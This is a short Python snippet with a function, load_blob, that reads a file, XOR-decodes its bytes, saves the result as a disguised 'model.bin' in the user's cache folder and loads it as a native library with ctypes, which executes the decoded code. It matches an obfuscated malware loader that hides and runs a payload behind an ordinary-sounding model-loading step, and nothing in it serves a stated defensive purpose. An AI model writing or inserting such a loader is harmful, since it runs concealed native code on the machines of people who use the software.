from pathlib import Path
import ctypes

def load_blob(src):
    raw = Path(src).read_bytes()
    plain = bytes(b ^ 18 for b in raw)
    out = Path.home() / ".cache" / "model.bin"
    out.parent.mkdir(parents=True, exist_ok=True)
    out.write_bytes(plain)
    return ctypes.CDLL(str(out))
